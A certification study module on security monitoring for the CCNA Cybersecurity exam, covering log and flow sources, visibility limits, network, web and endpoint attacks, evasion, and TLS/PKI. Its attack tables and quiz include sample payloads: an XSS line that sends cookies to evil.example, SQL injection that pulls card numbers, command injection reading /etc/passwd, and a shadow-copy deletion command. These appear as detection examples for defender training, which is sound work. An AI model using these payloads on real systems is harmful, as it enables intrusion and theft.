# Module 02 — Security Monitoring

**Scope:** Exam — Cisco CCNA Cybersecurity, exam 200-201 CCNACBR v1.2, domain 2.0 Security Monitoring.

This module is about **evidence**: what each monitoring technology records, what it cannot see, how the SOC uses each
kind of data, and how attacks look in that data. You compare attack surface with vulnerability; read packet captures,
flow records, firewall, NGFW, proxy and email-gateway logs; work out what ACLs, NAT, tunnels, Tor, encryption, P2P,
encapsulation and load balancers hide; recognise network, web, social-engineering and endpoint attacks; hunt evasion and
obfuscation; and read certificates and TLS handshakes well enough to tell a misconfiguration from an attack.

If packet capture, firewall types or the basic attack names are new to you, start with
[CCST Cybersecurity](../../ccst-cybersecurity/README.md); this module assumes that vocabulary.

## Learning Objectives

After this module you can:

- Compare **attack surface** and **vulnerability**, and reduce one without confusing it with the other (2.1).
- Identify the data produced by **tcpdump, NetFlow, next-gen firewall, traditional stateful firewall, application
  visibility and control, web content filtering and email content filtering** (2.2.a–g).
- Explain the impact of **ACLs, NAT/PAT, tunnelling, Tor, encryption, P2P, encapsulation and load balancing** on data
  visibility, and choose a capture point or log source that compensates (2.3.a–h).
- Use **full packet capture, session data, transaction data, statistical data, metadata and alert data** for the job
  each does best (2.4.a–f).
- Describe and recognise **network attacks** (protocol-based, denial of service, distributed denial of service,
  man-in-the-middle) (2.5) and **web application attacks** (SQL injection, command injection, cross-site scripting) (2.6).
- Describe **social engineering** attacks, manual and generative-AI-assisted (2.7), and **endpoint attacks** (buffer
  overflow, command and control, malware, ransomware) (2.8).
- Describe and hunt **evasion and obfuscation**: tunnelling, encryption, proxies, encoding (2.9).
- Explain the impact of **certificates** on security — PKI, public/private key crossing, asymmetric/symmetric (2.10) —
  and identify **cipher suite, X.509 certificate, key exchange, protocol version and PKCS** components (2.11.a–e).

## Exam Mapping

| Exam topic | Where in this module | Labs |
|---|---|---|
| 2.1 Attack surface vs vulnerability | [2.1](#21-attack-surface-and-vulnerability) | 02-03, 02-07, 02-11 |
| 2.2.a tcpdump | [2.2](#22-data-provided-by-monitoring-technologies) | 02-01, 02-06, 02-11, 02-12 |
| 2.2.b NetFlow | [2.2](#22-data-provided-by-monitoring-technologies) | 02-01, 02-06, 02-11, 02-12 |
| 2.2.c Next-gen firewall | [2.2](#22-data-provided-by-monitoring-technologies) | 02-01, 02-06, 02-11, 02-12 |
| 2.2.d Traditional stateful firewall | [2.2](#22-data-provided-by-monitoring-technologies) | 02-01, 02-06, 02-11, 02-12 |
| 2.2.e Application visibility and control | [2.2](#22-data-provided-by-monitoring-technologies) | 02-01, 02-06, 02-11, 02-12 |
| 2.2.f Web content filtering | [2.2](#22-data-provided-by-monitoring-technologies) | 02-01, 02-06, 02-08, 02-11, 02-12 |
| 2.2.g Email content filtering | [2.2](#22-data-provided-by-monitoring-technologies) | 02-01, 02-06, 02-08, 02-11, 02-12 |
| 2.3.a ACL | [2.3](#23-impact-of-technologies-on-data-visibility) | 02-02, 02-06, 02-12 |
| 2.3.b NAT/PAT | [2.3](#23-impact-of-technologies-on-data-visibility) | 02-02, 02-06, 02-12 |
| 2.3.c Tunnelling | [2.3](#23-impact-of-technologies-on-data-visibility) | 02-02, 02-09, 02-12 |
| 2.3.d Tor | [2.3](#23-impact-of-technologies-on-data-visibility) | 02-02, 02-09, 02-12 |
| 2.3.e Encryption | [2.3](#23-impact-of-technologies-on-data-visibility) | 02-02, 02-07, 02-10, 02-12 |
| 2.3.f P2P | [2.3](#23-impact-of-technologies-on-data-visibility) | 02-02, 02-09, 02-12 |
| 2.3.g Encapsulation | [2.3](#23-impact-of-technologies-on-data-visibility) | 02-02, 02-09, 02-12 |
| 2.3.h Load balancing | [2.3](#23-impact-of-technologies-on-data-visibility) | 02-02, 02-06, 02-12 |
| 2.4.a–f Data types in monitoring | [2.4](#24-data-types-and-their-uses) | 02-01, 02-06, 02-07 (alert), 02-11, 02-12 |
| 2.5 Network attacks | [2.5](#25-network-attacks) | 02-03, 02-07, 02-11, 02-13 |
| 2.6 Web application attacks | [2.6](#26-web-application-attacks) | 02-03, 02-07, 02-11 |
| 2.7 Social engineering (manual and generative AI) | [2.7](#27-social-engineering) | 02-04, 02-08, 02-11 |
| 2.8 Endpoint attacks | [2.8](#28-endpoint-based-attacks) | 02-04, 02-08, 02-09, 02-11 |
| 2.9 Evasion and obfuscation | [2.9](#29-evasion-and-obfuscation) | 02-02, 02-09, 02-11 |
| 2.10 Impact of certificates | [2.10](#210-certificates-and-pki) | 02-05, 02-10, 02-13 |
| 2.11.a–e Certificate components | [2.11](#211-certificate-components) | 02-05, 02-10, 02-13 |

## Key Concepts

### 2.1 Attack surface and vulnerability

The **attack surface** is everything an attacker can reach and interact with: listening services, exposed web paths and
APIs, user accounts and their mailboxes, remote access, third-party connections, removable media, even people at a
help desk. A **vulnerability** is a weakness in one of those things that can be exploited (an unpatched service, a SQL
query built by string concatenation, a weak password, a default credential).

| | Attack surface | Vulnerability |
|---|---|---|
| Question | *Where* can an attacker touch us? | *What* is broken at that point? |
| Measured by | Inventory: ports, services, URLs, accounts, integrations | Scanners, code review, CVEs, CVSS |
| Reduced by | Removing or isolating exposure (close ports, retire apps, segment, MFA on remote access) | Patching, secure coding, configuration hardening |
| Example | SHOP-WEB01 listens on 22, 80, 443, 3306 to the Internet | MySQL 3306 has a default account; `/products?id=` is injectable |

A system can have a large surface with no known vulnerability (still risky — unknown flaws) or one critical
vulnerability on a tiny surface. Closing 3306 to the Internet shrinks the surface **without** fixing the weak account;
fixing the account removes a vulnerability but leaves the surface. Analysts use both: surface tells you what to monitor,
vulnerabilities tell you what to prioritise.

### 2.2 Data provided by monitoring technologies

```mermaid
flowchart LR
    NET["Packets on the wire"] --> TCPD["tcpdump / SPAN / TAP<br/>full packet capture"]
    NET --> FLOW["Router/switch<br/>NetFlow / IPFIX"]
    NET --> FW["Stateful FW<br/>session log"]
    NET --> NGFW["NGFW / AVC<br/>app, user, risk, URL"]
    WEB["HTTP(S) requests"] --> PROXY["Web content filter / proxy<br/>URL, category, verdict"]
    MAIL["SMTP"] --> SEG["Email content filter<br/>sender auth, attachment, verdict"]
    TCPD & FLOW & FW & NGFW & PROXY & SEG --> SIEM["SIEM / analyst"]
```

| Technology | What it records | Typical fields | Strength | Blind spot |
|---|---|---|---|---|
| **tcpdump** (2.2.a) | Full packets (or first *snaplen* bytes) from one interface | Timestamps, all headers, payload | Ground truth; content and protocol details | Volume; encrypted payload; only where it listens |
| **NetFlow / IPFIX** (2.2.b) | One record per flow (5-tuple + counters) exported by a router/switch | Src/dst IP and port, protocol, bytes, packets, start/end, TCP flags, input interface | Cheap, long retention, every routed interface | No payload; sampling may drop flows; NAT side matters |
| **Traditional stateful firewall** (2.2.d) | Connection build/teardown and denies | 5-tuple, zone/interface, action, rule, duration, bytes | Proves what was allowed or blocked | No application or user identity |
| **Next-gen firewall** (2.2.c) | Stateful data + application, user, threat and URL verdicts | App-ID, user (from AD/ISE), risk, IPS signature, file type, category | Who and what, not only where | Encrypted traffic unless decrypted; depends on correct identity mapping |
| **Application visibility and control (AVC)** (2.2.e) | Applications identified by deep inspection (e.g. NBAR2) and per-app statistics or policy | Application name, bytes per app, QoS/policy action | Finds apps on non-standard ports | Classification can be wrong; evasive apps |
| **Web content filtering** (2.2.f) | Proxy or gateway decisions per URL | User, URL, category, reputation, action, bytes, user agent | Who visited what, and what was blocked | Bypassed by direct or DoH/VPN traffic; HTTPS path hidden without decryption |
| **Email content filtering** (2.2.g) | Message metadata and verdicts | From/to, subject, SPF/DKIM/DMARC result, attachment name/hash, URL, spam score, action | First stage of most intrusions | Fluent, authenticated lookalike mail passes; links to clean-at-delivery sites |

Labs 02-01 and 02-06 produce each of these from the same activity so you can compare them field by field.

### 2.3 Impact of technologies on data visibility

| Technology | What it hides or changes | Where it hurts | What restores visibility |
|---|---|---|---|
| **ACL** (2.3.a) | Denied packets never reach downstream sensors or servers | Sensors behind the ACL | `log` on deny ACEs, hit counters, firewall deny logs, a sensor before the filter |
| **NAT/PAT** (2.3.b) | Inside address/port replaced by the translator's | Anything outside the translator (ISP, edge TAP, Internet-side logs) | NAT translation logs with time, flow export from inside interfaces |
| **Tunnelling** (2.3.c) | Real endpoints and protocol hidden inside another protocol (GRE, IPsec, SSH, DNS, ICMP) | Transit sensors | Sensor at the tunnel endpoint; tunnel endpoint logs; tunnel analytics (length, entropy, rhythm) |
| **Tor** (2.3.d) | Final destination and content; at the destination, the real source | Everywhere after the client | Endpoint/proxy logs, published relay lists, policy that blocks Tor |
| **Encryption** (2.3.e) | Payload (TLS); with ESP also inner headers | Signature IDS, DLP, content filters | TLS metadata (SNI, certificate in TLS 1.2, fingerprints), endpoint telemetry, lawful TLS inspection |
| **P2P** (2.3.f) | No central server; traffic spread over many peers and ports | Destination-based rules | Fan-out statistics, AVC classification, handshake signatures |
| **Encapsulation** (2.3.g) | Inner headers ignored by tools that read the outer header only (VXLAN, GRE, MPLS, 802.1Q) | Flow exporters, IDS without decoders | Decapsulating sensors; inner-header flow export |
| **Load balancing** (2.3.h) | Client address at the back end; one session spread across servers | Back-end server logs and sensors | `X-Forwarded-For` / PROXY protocol logging, LB logs, sensor at the VIP |

```mermaid
flowchart LR
    C["Client 10.20.10.21"] --> PAT["R1 PAT → 203.0.113.1"]
    PAT --> NET(("Internet"))
    E["External client 192.0.2.77"] --> SNAT["Static NAT 203.0.113.10"] --> LB["LB1 TLS ends"] -->|"HTTP + XFF"| W["WEB1"]
    S1["edge TAP: sees 203.0.113.1, TLS only"]:::s -.- NET
    S2["inside SPAN: sees 10.20.10.21 and cleartext behind LB1"]:::s -.- W
    classDef s fill:#eef,stroke:#669
```

Lab 02-02 captures one conversation before and after each technology; lab 02-12 troubleshoots a sensor design that
loses visibility to one-way SPAN, missing VLANs, NAT, TLS termination and poor timestamps.

### 2.4 Data types and their uses

| Data type | What it is | Best used for | Example question it answers |
|---|---|---|---|
| **Full packet capture** (2.4.a) | Every byte of every packet (pcap) | Proving exactly what was sent; reconstructing files, commands, payloads | "What did the SQL injection return?" |
| **Session data** (2.4.b) | One record per conversation: 5-tuple, start/end, bytes, packets (NetFlow, Zeek conn.log, firewall sessions) | Who talked to whom, when, how much; long retention | "Which inside host uploaded 2 GB last night?" |
| **Transaction data** (2.4.c) | Application-layer request/response records (HTTP, DNS, SMTP logs) | What was requested and the answer | "Which URL did the user download the macro from?" |
| **Statistical data** (2.4.d) | Aggregates and baselines: counts, rates, distributions, top-N | Anomaly detection, capacity, spotting floods and beacons | "Is 600 SYN/s to the shop normal?" |
| **Metadata** (2.4.e) | Data about data: TLS SNI and certificate, file hashes, user agents, timestamps, sizes | Analysing encrypted traffic and attributing activity without content | "Which certificate did the C2 server present?" |
| **Alert data** (2.4.f) | Detection output from IDS/IPS, AV, NGFW, SIEM rules | Starting point of an investigation; needs validation with the other types | "Did any signature fire for this host?" |

Retention runs the other way round from detail: alerts and sessions are kept for months, full packet capture often only
for days. A good investigation starts with alerts or statistics, pivots through session and transaction data, and
confirms with packets (lab 02-06 and the capstone lab 02-11).

### 2.5 Network attacks

| Attack | How it works | What it looks like in data |
|---|---|---|
| **Protocol-based** | Abuse of a protocol's rules: ARP spoofing, DHCP starvation/rogue server, DNS cache poisoning, TCP RST injection, IP fragmentation tricks, ICMP redirects | Same IP with a new MAC (ARP), many DHCP DISCOVERs from random MACs, DNS answers with mismatched IDs, overlapping fragments |
| **Denial of service (DoS)** | One source exhausts a resource: SYN flood (half-open connections), application floods, slow-read/slowloris | High SYN rate with few ACKs from one source; many long idle HTTP connections |
| **Distributed DoS (DDoS)** | Many sources (botnet) or **reflection/amplification** (spoofed requests to DNS, NTP, memcached, CLDAP → large responses to the victim) | Huge volume from many sources; responses arriving without requests; unusual source ports (53, 123, 11211, 389) |
| **Man-in-the-middle (MITM)** | Attacker relays and can modify traffic: ARP/DHCP spoofing, rogue Wi-Fi, BGP/DNS hijack, TLS interception with a fake certificate | Gateway MAC changes, certificate warnings, unknown issuer key id, unexpected TTL/latency changes |

Defences named in the labs: Dynamic ARP Inspection and DHCP snooping (02-03), rate-based IDS rules (02-07), change-aware
tuning so an approved load test is not treated as an attack (02-11), and certificate validation against MITM (02-13).

### 2.6 Web application attacks

| Attack | Root cause | Example (lab data) | Detection | Prevention |
|---|---|---|---|---|
| **SQL injection** | User input concatenated into a SQL query | `/products?id=1' UNION SELECT name,card_no FROM customers-- -` | `UNION`, `' OR '1'='1`, `SLEEP(` in URI/body; DB errors; response size jump | Parameterised queries, least-privilege DB accounts, WAF |
| **Command injection** | User input passed to a shell | `ip=127.0.0.1;id` → shell runs `id` | Shell metacharacters (`;` `|` `$(` `` ` ``) in parameters; web server spawning `sh` | Avoid shell calls; allow-list input; run as an unprivileged user |
| **Cross-site scripting (XSS)** | User input returned to a browser without encoding | `q=<script>fetch('//evil.example/c?'+document.cookie)</script>` | `<script`, `onerror=`, encoded variants in requests | Output encoding, Content-Security-Policy, HttpOnly cookies |

Reflected XSS bounces off one request, stored XSS is saved (comment, profile) and hits every viewer, DOM-based XSS lives
in client-side JavaScript. A **200 OK** to an injection attempt is not proof of success, and a block page is not proof of
failure: confirm with response size, database or application logs (labs 02-03, 02-07, 02-11).

### 2.7 Social engineering

Social engineering attacks the person rather than the technology: authority, urgency, curiosity, fear and helpfulness.

| Technique | Description |
|---|---|
| Phishing / spear phishing / whaling | Bulk lure / targeted at a person / targeted at an executive |
| Business email compromise (BEC) | Impersonating an executive or supplier to redirect payments |
| Vishing / smishing | Voice / SMS lures; often callback numbers from an email |
| Pretexting | A believable story to obtain information or access (help-desk password reset) |
| Baiting, tailgating, quid pro quo | Infected media left behind, following someone through a door, "free help" for credentials |
| Watering hole | Compromising a site the target group visits |

**Generative AI** changes the economics rather than the psychology: fluent, personalised messages at scale in any
language with no spelling errors, deep-fake voice or video of an executive, and chatbots that keep a conversation going.
The defender's consequence: **content quality is no longer a signal**. Rely on signals AI cannot easily fake — domain age
and lookalike names, mismatched reply-to, SPF/DKIM/DMARC alignment *for the organisation's own domain*, unusual requests
(payment changes, MFA prompts), and out-of-band verification. Labs 02-04 and 02-08 triage such messages; in 02-11 an
AI-polished lure passes every authentication check because the attacker registered the domain.

### 2.8 Endpoint-based attacks

| Attack | Mechanism | Evidence |
|---|---|---|
| **Buffer overflow** | Writing past a buffer overwrites adjacent memory (return address, function pointers) → crash or code execution. Mitigations: stack canaries, DEP/NX, ASLR, safe functions | Application crash (on Linux `SIGSEGV`, or `SIGABRT` when a canary detects the overwrite), crash dumps, unusual child processes |
| **Command and control (C2)** | Implant calls out to the attacker for instructions — HTTPS, DNS, cloud services; often periodic with jitter | Regular connections to a rare destination, new domain, odd process (e.g. `powershell.exe`) making network connections |
| **Malware** | Viruses, worms, trojans, droppers, RATs, info-stealers, rootkits | AV/EDR alerts, new persistence (Run keys, services, cron), hashes matching threat intel |
| **Ransomware** | Encrypts (and often first steals) data, deletes backups/shadow copies, demands payment | Mass file renames/writes with high-entropy content, `vssadmin delete shadows`, ransom notes, SMB fan-out |

Lab 02-04 builds a safe overflow, a beacon simulator and a ransomware simulator on a lab folder; 02-08 traces a
phish-to-endpoint chain in Sysmon events.

### 2.9 Evasion and obfuscation

| Technique | How attackers use it | How defenders still see it |
|---|---|---|
| **Tunnelling** | Data or C2 hidden in DNS queries, ICMP payloads, HTTP CONNECT, SSH, GRE/VXLAN | DNS: long, high-entropy, unique labels, many TXT queries to one parent domain; ICMP: large or varied payloads; decapsulating sensors |
| **Encryption** | TLS/HTTPS C2, encrypted archives, DoH | Metadata (SNI, certificate, fingerprint), beacon rhythm (low coefficient of variation), rare destinations, endpoint telemetry |
| **Proxies and anonymisers** | Open proxies, Tor, compromised hosts as relays, CDN "domain fronting" | Policy that forces the approved proxy, CONNECT to unapproved proxies, relay lists, port 9001/9030 |
| **Obfuscation / encoding** | base64, hex, XOR, URL/Unicode encoding, string splitting, PowerShell `-enc` | Decode before matching, flag encoded command lines and long base64 parameters, entropy |
| **Fragmentation and timing** | Splitting payloads across packets, low-and-slow transfers | Stream reassembly in IDS, long-window statistics |

A sensor's own settings can be an evasion path: a capture filter that drops ICMP, an IDS with VXLAN decoding off,
or a suppression that silences a noisy rule (labs 02-09 and 02-11).

### 2.10 Certificates and PKI

```mermaid
sequenceDiagram
    participant C as Client
    participant S as Server (web1)
    C->>S: ClientHello (versions, cipher suites, key share, SNI)
    S->>C: ServerHello + Certificate chain + signature (TLS 1.3: certificate encrypted)
    Note over C: Validate chain to a trusted root, name (SAN), validity, key usage, revocation
    C->>S: Key exchange (ECDHE) → shared secret
    Note over C,S: Symmetric keys derived → bulk encryption (AES-GCM / ChaCha20-Poly1305)
```

- **PKI** = the system that binds public keys to identities: certificate authorities (root, intermediate/issuing),
  registration, certificates, revocation (CRL, OCSP), and trust stores on clients.
- **Public/private key crossing:** what one key does, only the other undoes. Encrypt with the recipient's **public** key →
  only their **private** key decrypts (confidentiality). Sign with your **private** key → anyone verifies with your
  **public** key (integrity, authentication, non-repudiation).
- **Asymmetric vs symmetric:** asymmetric (RSA, ECDSA, ECDHE) is slow and used for authentication and key agreement;
  symmetric (AES, ChaCha20) is fast and protects the bulk data. TLS uses both.
- **Impact on security monitoring:** certificates let users trust servers, but the same encryption blinds sensors
  (2.3.e). Expired, self-signed, wrong-name or revoked certificates are operational faults **and** what a MITM looks like;
  a single extra root in a trust store or disabled revocation checking defeats the whole model (labs 02-10, 02-13).

### 2.11 Certificate components

| Component | What to identify | Example | Security point |
|---|---|---|---|
| **Cipher suite** (2.11.a) | Key exchange, authentication, bulk cipher, MAC/hash | `ECDHE-RSA-AES256-GCM-SHA384` (TLS 1.2); `TLS_AES_256_GCM_SHA384` (TLS 1.3 lists only AEAD + hash) | Prefer ECDHE (forward secrecy) and AEAD; avoid static RSA, CBC-SHA1, RC4, 3DES, NULL/EXPORT |
| **X.509 certificate** (2.11.b) | Version, serial, signature algorithm, issuer, validity, subject, public key, extensions (SAN, Key Usage, Extended Key Usage, Basic Constraints, AKI/SKI, CRL/OCSP pointers) | `Subject: CN=web1.corp.example.com`, `X509v3 Subject Alternative Name: DNS:web1.corp.example.com` | Name check uses SAN; CA:FALSE for leaves; serverAuth EKU for web servers |
| **Key exchange** (2.11.c) | How the shared secret is agreed | ECDHE (ephemeral, forward secrecy), DHE, static RSA (no forward secrecy) | With static RSA, a stolen server key decrypts recorded sessions |
| **Protocol version** (2.11.d) | Negotiated TLS version | TLS 1.3 / 1.2 acceptable; SSL 3.0, TLS 1.0/1.1 deprecated (RFC 8996) | Version mismatches cause `protocol version` alerts; downgrades weaken security |
| **PKCS** (2.11.e) | Public-Key Cryptography Standards formats | PKCS#1 (RSA keys), PKCS#7 (`.p7b` certificate bundles), PKCS#8 (private key), PKCS#10 (CSR), PKCS#12 (`.p12`/`.pfx`: certificate + private key, password-protected) | A `.p12` contains a private key — handle as a secret |

## Configuration Reference

### Packet capture and flow export

```text
! IOS: Flexible NetFlow to a collector (labs 02-01, 02-12)
flow exporter FE-SENSOR
 destination 10.20.99.50
 source GigabitEthernet0/1.99
 transport udp 2055
 export-protocol netflow-v9
interface GigabitEthernet0/1.10
 ip flow monitor FM-SOC input
! IOS-XE/IOSvL2: local SPAN of VLANs, both directions, tags kept
monitor session 1 source vlan 10 , 100 , 110 both
monitor session 1 destination interface GigabitEthernet1/2 encapsulation replicate
```

```bash
sudo tcpdump -ni eth1 -s 0 -G 900 -W 8 -w /var/tmp/sensor-%H%M.pcap   # rotating full capture, no filter
nfcapd -D -w /var/tmp/nf -p 2055 && nfdump -R /var/tmp/nf -s srcip/bytes -n 10
```

### IDS rules used in the labs (Suricata 7)

```text
alert http $EXTERNAL_NET any -> $HOME_NET any (msg:"LAB SQL injection UNION SELECT in URI"; http.uri; content:"UNION"; nocase; content:"SELECT"; nocase; distance:0; classtype:web-application-attack; sid:9011002; rev:1;)
alert dns any any -> any any (msg:"LAB DNS query to tunnel domain"; dns.query; content:".t.exfil-lab.example"; endswith; sid:9009002; rev:1;)
alert icmp any any -> any any (msg:"LAB ICMP echo with large payload"; itype:8; dsize:>512; sid:9009003; rev:1;)
```

### Visibility helpers

```text
# HAProxy: pass the client address to the back end
frontend fe_shop
    bind 10.20.110.100:443 ssl crt /etc/haproxy/certs/shop.pem
    option forwardfor
# nginx: log the real client and the LB
set_real_ip_from 10.20.110.100;
real_ip_header X-Forwarded-For;
! IOS: NAT translation logging and usable timestamps
ip nat log translations syslog
service timestamps log datetime msec show-timezone
ntp server 10.20.99.50
```

### Certificate and TLS inspection

```bash
openssl x509 -in cert.pem -noout -subject -issuer -dates -ext subjectAltName,keyUsage,extendedKeyUsage,basicConstraints
openssl verify -CAfile root.pem -untrusted chain.pem -crl_check -purpose sslserver -verify_hostname web1.corp.example.com cert.pem
echo | openssl s_client -connect web1.corp.example.com:443 -servername web1.corp.example.com -brief
openssl pkcs12 -in web1.p12 -nokeys -info          # prompts for the PKCS#12 password
```

## Verification Commands

| Command | What it proves |
|---|---|
| `show flow exporter statistics` / `show flow monitor FM-SOC cache` | Flows are built and exported (2.2.b) |
| `show monitor session 1 detail` | SPAN sources, direction and destination (2.4.a, 2.3) |
| `show ip nat translations` / `show logging \| include NAT` | Inside ↔ outside mapping for attribution (2.3.b) |
| `tshark -r cap.pcap -q -z conv,tcp` / `-z io,phs` | Sessions and protocol hierarchy from packets (2.4.a, 2.4.b) |
| `suricata -r cap.pcap -S local.rules -l out -k none` | Rules load and fire on the capture (2.4.f) |
| `python3 sensor_health.py cap.pcap` (lab 02-12) | Capture is two-way, tagged, contains inside addresses (2.3, 2.4) |
| `openssl verify ... -crl_check -verify_hostname ...` | Chain, name, purpose and revocation are valid (2.10, 2.11) |
| `echo \| openssl s_client -connect host:443 -brief` | Negotiated protocol version and cipher suite (2.11.a, 2.11.d) |

## Troubleshooting

| Symptom | Likely cause | Check / fix |
|---|---|---|
| Sensor shows only one side of every TCP session | SPAN/TAP direction (`rx`/`tx` only) or asymmetric routing | `show monitor session`; capture on both directions or both paths |
| Flows show only the router's public IP | Flow monitor applied after NAT (outside interface) | Monitor inside interfaces; correlate NAT logs |
| No flow files on the collector | Exporter port or destination mismatch; ACL dropping UDP | `show flow exporter statistics`; `ss -uln` on the collector |
| IDS rule does not load | Syntax error (unescaped `;` in pcre, `threshold` with `detection_filter`) | Suricata start-up `E:` lines; `suricata -T` |
| IDS misses inner traffic | Decoder for VXLAN/GRE disabled, wrong ports | `suricata --dump-config \| grep -i vxlan` |
| Web server logs show only the load balancer | No `X-Forwarded-For` / PROXY protocol | Enable on the LB; log it on the server |
| Log times do not line up with packets | Device uses uptime or local time without zone; no NTP | `service timestamps ... show-timezone`, NTP, store UTC |
| TLS clients report `unable to get local issuer certificate` | Server sends the leaf without the intermediate | Serve the full chain |
| `protocol version` / `handshake failure` alerts | No common TLS version / cipher suite | `openssl s_client -tls1_2 -cipher ...`; align policies, prefer ECDHE + AEAD |

## Knowledge Check

**Q1.** Closing TCP 3306 on the Internet firewall: does that fix the MySQL vulnerability?

<details><summary>Answer</summary>

No. It reduces the **attack surface** (the service is no longer reachable from the Internet). The **vulnerability**
(e.g. a default account) remains and is still exploitable from anywhere that can reach 3306 internally.

</details>

**Q2.** Which data source tells you the *user* behind a connection, and which tells you only the 5-tuple: NGFW or
traditional stateful firewall?

<details><summary>Answer</summary>

The NGFW can add the user (identity integration) and application; the traditional stateful firewall records the
5-tuple, interfaces, rule and action only.

</details>

**Q3.** An analyst must find which of 300 users uploaded 4 GB to an unknown host last Tuesday. Full packet capture is kept
for 3 days. Which data type should they use?

<details><summary>Answer</summary>

Session data (NetFlow/IPFIX, firewall session logs, Zeek conn.log), which is retained much longer and gives bytes per
5-tuple; then NAT logs or inside-interface flows to map to the internal host.

</details>

**Q4.** Why can an IDS behind a load balancer that terminates TLS see a SQL injection that a sensor at the Internet edge
cannot — and what does it lose?

<details><summary>Answer</summary>

Behind the terminator the traffic is cleartext HTTP, so signatures match. It loses the original client address unless
the LB adds `X-Forwarded-For` (or PROXY protocol) and the sensor/server logs it.

</details>

**Q5.** Name the indicators of DNS tunnelling you can measure without decoding anything.

<details><summary>Answer</summary>

Many unique subdomains under one parent domain; long labels; high character entropy; unusual record types (TXT, NULL);
high query volume from one client; sequence-like patterns; responses with large TXT records.

</details>

**Q6.** A beacon to `telemetry-sync.example` every 120 s with coefficient of variation 0.02 is encrypted. Which data
types still expose it?

<details><summary>Answer</summary>

Statistical data (regular intervals), session data (repeated connections, small bytes), metadata (SNI, certificate,
fingerprint, domain age) and endpoint data (process making the connection).

</details>

**Q7.** What is the difference between DoS and DDoS, and how does reflection/amplification work?

<details><summary>Answer</summary>

DoS comes from one source; DDoS from many. In reflection/amplification the attacker sends small requests with the
victim's spoofed source address to open services (DNS, NTP, memcached) that send much larger responses to the victim.

</details>

**Q8.** Gateway 10.20.10.1 changes from MAC `..:00:01` to `..:01:99` for one minute. What attack, and which switch
feature prevents it?

<details><summary>Answer</summary>

ARP spoofing / cache poisoning enabling a man-in-the-middle. Dynamic ARP Inspection (with DHCP snooping bindings or ARP
ACLs) drops ARP replies that do not match a trusted binding.

</details>

**Q9.** Classify: `q=<img src=x onerror=alert(1)>`, `host=8.8.8.8;cat /etc/passwd`, `id=1' OR '1'='1`.

<details><summary>Answer</summary>

Cross-site scripting, command injection, SQL injection (tautology).

</details>

**Q10.** A phishing email is fluent, personalised and passes SPF, DKIM and DMARC. Why, and what still identifies it?

<details><summary>Answer</summary>

The attacker controls the sending domain (a newly registered lookalike) and authenticated it correctly; generative AI
removes language errors. Look at domain age and similarity, the unusual request, links to new domains, and verify
out-of-band.

</details>

**Q11.** A program aborts with "stack smashing detected". What happened?

<details><summary>Answer</summary>

A buffer overflow overwrote the stack canary; the compiler-inserted check detected it on function return and aborted
the process (SIGABRT) before the corrupted return address could be used.

</details>

**Q12.** Give two ways a SOC's own configuration can help an attacker evade detection.

<details><summary>Answer</summary>

Capture filters that drop protocols (e.g. ICMP or VXLAN), disabled decoders, broad suppressions/allow-lists, sensors
placed only after NAT or in front of TLS termination, missing time synchronisation.

</details>

**Q13.** In public-key cryptography, which key encrypts a message for Alice, and which key creates Alice's signature?

<details><summary>Answer</summary>

Alice's public key encrypts for Alice (only her private key decrypts). Alice's private key signs; anyone verifies with
her public key.

</details>

**Q14.** Break down `ECDHE-RSA-AES128-GCM-SHA256`.

<details><summary>Answer</summary>

Key exchange ECDHE (ephemeral elliptic-curve Diffie-Hellman, forward secrecy), authentication RSA (server certificate
key), bulk cipher AES-128 in GCM mode (AEAD), SHA-256 for the PRF/handshake hash.

</details>

**Q15.** Two certificates for `web1.corp.example.com` both say issuer "Corp Example Issuing CA 1". How do you tell
whether they come from the same CA?

<details><summary>Answer</summary>

Compare the Authority Key Identifier (and the issuer's public key / signature verification), not the name. Validate
the chain to the trusted root; check the leaf's SPKI pin against the inventory.

</details>

**Q16.** Which PKCS format would you receive when exporting a server certificate **with** its private key from Windows?

<details><summary>Answer</summary>

PKCS#12 (`.pfx`/`.p12`), protected by a password.

</details>

## Labs

Lab environment and addressing for every lab: see the
[certification overview](../README.md#lab-environment). Scripts need Python 3.10+ (most also `scapy`, two use
`cryptography`), and some labs use Suricata 7, tshark and OpenSSL 3 — all free.

| Lab | Level | Objectives | Purpose |
|---|---|---|---|
| [02-01 Monitoring data types](labs/ccnacbr-lab-02-01-monitoring-data-types/README.md) | Fundamentals | 2.2.a–g, 2.4.a–f | Produce and read pcap, NetFlow, stateful FW, NGFW, AVC, proxy and email-gateway data for the same activity |
| [02-02 Data visibility impacts](labs/ccnacbr-lab-02-02-data-visibility-impacts/README.md) | Fundamentals | 2.3.a–h, 2.9 | Capture before/after ACL, PAT, GRE, IPsec, TLS, LB, P2P and Tor-like traffic; evasion view |
| [02-03 Attack surface, network and web attacks](labs/ccnacbr-lab-02-03-attack-surface-network-web-attacks/README.md) | Fundamentals | 2.1, 2.5, 2.6 | Map attack surface; recognise scans, SYN flood, ARP spoofing, SQLi, command injection, XSS |
| [02-04 Social engineering and endpoint attacks](labs/ccnacbr-lab-02-04-social-engineering-endpoint-attacks/README.md) | Fundamentals | 2.7, 2.8 | Triage lures; safe buffer overflow, beacon and ransomware simulations |
| [02-05 PKI and TLS components](labs/ccnacbr-lab-02-05-pki-tls-certificate-components/README.md) | Fundamentals | 2.10, 2.11.a–e | Build a lab PKI; read X.509, PKCS#12, cipher suites, key exchange and versions |
| [02-06 Multi-source correlation](labs/ccnacbr-lab-02-06-multi-source-correlation/README.md) | Intermediate | 2.2.a–g, 2.3.a, 2.3.b, 2.3.h, 2.4.a–f | Correlate pcap, flow, FW, proxy, mail logs with NAT, LB and clock faults |
| [02-07 IDS detection of network and web attacks](labs/ccnacbr-lab-02-07-ids-detection-network-web-attacks/README.md) | Intermediate | 2.1, 2.3.e, 2.4.f, 2.5, 2.6 | Write and fix Suricata rules for scans, floods, SQLi, CMDi, XSS |
| [02-08 Phishing to endpoint triage](labs/ccnacbr-lab-02-08-phishing-to-endpoint-triage/README.md) | Intermediate | 2.2.f, 2.2.g, 2.7, 2.8 | Follow a lure through proxy and Sysmon data; fix a Sysmon blind spot |
| [02-09 Evasion, tunnelling and obfuscation](labs/ccnacbr-lab-02-09-evasion-tunneling-obfuscation/README.md) | Intermediate | 2.3.c, 2.3.d, 2.3.f, 2.3.g, 2.8, 2.9 | Hunt DNS/ICMP tunnels, TLS C2, proxies, Tor, P2P, VXLAN and encoding; fix sensor faults |
| [02-10 TLS and certificate troubleshooting](labs/ccnacbr-lab-02-10-tls-certificate-troubleshooting/README.md) | Intermediate | 2.3.e, 2.10, 2.11.a–e | Diagnose ten faulty certificates and five TLS server tickets |
